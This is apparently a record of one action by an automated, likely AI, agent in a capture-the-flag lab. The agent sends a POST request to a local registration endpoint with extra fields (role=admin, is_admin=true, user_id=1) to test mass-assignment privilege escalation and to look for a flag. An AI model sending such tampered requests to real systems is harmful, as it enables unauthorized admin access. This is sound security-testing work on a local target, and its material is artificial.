# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 向step1注入隐藏字段测试参数篡改

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查注入隐藏字段后响应是否异常或泄露信息","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"headers\": \"Cookie: csrftoken=aqL1h64Wk20xJgU5dWl8M7cVmR0Bhpcg\", \"https\": \"auto\", \"keyword\": \"flag\", \"method\": \"POST\", \"post-params\": \"csrfmiddlewaretoken=aqL1h64Wk20xJgU5dWl8M7cVmR0Bhpcg\u0026name=testuser\u0026password=testpass1234\u0026user_id=1\u0026role=admin\u0026is_admin=true\", \"redirect-times\": 3, \"regexp-match\": \"flag\\\\{|admin|error|Traceback|forbidden|403|500\", \"show-request\": \"yes\", \"timeout\": 10, \"url\": \"http://127.0.0.1:32790/accounts/register/step1/\"}","human_readable_thought":"向step1注入隐藏字段测试参数篡改","identifier":"logic_bypass_hidden_param_tamper","next_movements":[{"id":"logic_bypass_hidden_param_tamper","op":"doing"}]}
```

